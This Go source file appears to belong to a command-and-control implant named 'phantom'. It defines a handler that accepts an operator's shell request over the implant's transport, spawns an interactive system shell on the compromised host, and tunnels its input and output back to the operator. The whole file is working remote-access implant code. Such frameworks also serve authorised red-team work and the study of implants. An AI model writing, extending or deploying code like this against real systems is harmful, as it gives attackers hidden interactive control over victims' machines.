package tunnel_handlers


import (

	"log"

	"io"

	"github.com/cryptdefender3232/phantom/implant/phantom/shell"
	"github.com/cryptdefender3232/phantom/implant/phantom/transports"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"google.golang.org/protobuf/proto"
)

func ShellReqHandler(envelope *phantompb.Envelope, connection *transports.Connection) {

	shellReq := &phantompb.ShellReq{}
	err := proto.Unmarshal(envelope.Data, shellReq)
	if err != nil {
		log.Printf("[shell] Failed to unmarshal protobuf %s", err)
		shellResp, _ := proto.Marshal(&phantompb.Shell{
			Response: &commonpb.Response{
				Err: err.Error(),
			},
		})
		reportError(envelope, connection, shellResp)
		return
	}

	shellPath := shell.GetSystemShellPath(shellReq.Path)
	rows := shellReq.GetRows()
	cols := shellReq.GetCols()
	if rows > 0xffff {
		rows = 0xffff
	}
	if cols > 0xffff {
		cols = 0xffff
	}
	systemShell, err := shell.StartInteractive(shellReq.TunnelID, shellPath, shellReq.EnablePTY, uint16(rows), uint16(cols))
	if systemShell == nil {
		log.Printf("[shell] Failed to get system shell")
		shellResp, _ := proto.Marshal(&phantompb.Shell{
			Response: &commonpb.Response{
				Err: err.Error(),
			},
		})
		reportError(envelope, connection, shellResp)
		return
	}

	if err != nil {
		log.Printf("[shell] Failed to spawn! err: %v", err)
		shellResp, _ := proto.Marshal(&phantompb.Shell{
			Response: &commonpb.Response{
				Err: err.Error(),
			},
		})
		reportError(envelope, connection, shellResp)
		return
	} else {
		log.Printf("[shell] Process spawned!")
	}

	tunnel := transports.NewTunnel(
		shellReq.TunnelID,
		systemShell.Stdin,
		systemShell.Stdout,
		systemShell.Stderr,
	)
	connection.AddTunnel(tunnel)

	shellResp, _ := proto.Marshal(&phantompb.Shell{
		Pid:      uint32(systemShell.Command.Process.Pid),
		Path:     shellReq.Path,
		TunnelID: shellReq.TunnelID,
	})
	connection.Send <- &phantompb.Envelope{
		ID:   envelope.ID,
		Data: shellResp,
	}

	cleanup := func(reason string, err error) {
		log.Printf("[shell] Closing tunnel request %d (%s). Err: %v", tunnel.ID, reason, err)

		systemShell.Stop()

		tunnelClose, _ := proto.Marshal(&phantompb.TunnelData{
			Closed:   true,
			TunnelID: tunnel.ID,
		})
		connection.Send <- &phantompb.Envelope{
			Type: phantompb.MsgTunnelClose,
			Data: tunnelClose,
		}

		systemShell.Wait()
	}

	for _, rc := range tunnel.Readers {
		if rc == nil {
			continue
		}
		go func(outErr io.ReadCloser) {
			tWriter := tunnelWriter{
				conn: connection,
				tun:  tunnel,
			}
			log.Printf("[shell] tWriter: %v outErr: %v", tWriter, outErr)
			_, err := io.Copy(tWriter, outErr)

			if err != nil {
				cleanup("io error", err)
				return
			}
			err = systemShell.Wait()
			if err != nil {
				cleanup("shell wait error", err)
				return
			}
			if systemShell.Command.ProcessState != nil {
				if systemShell.Command.ProcessState.Exited() {
					cleanup("process terminated", nil)
					return
				}
			}
			if err == io.EOF {
				cleanup("EOF", err)
				return
			}
		}(rc)
	}

	log.Printf("[shell] Started shell with tunnel ID %d", tunnel.ID)

}
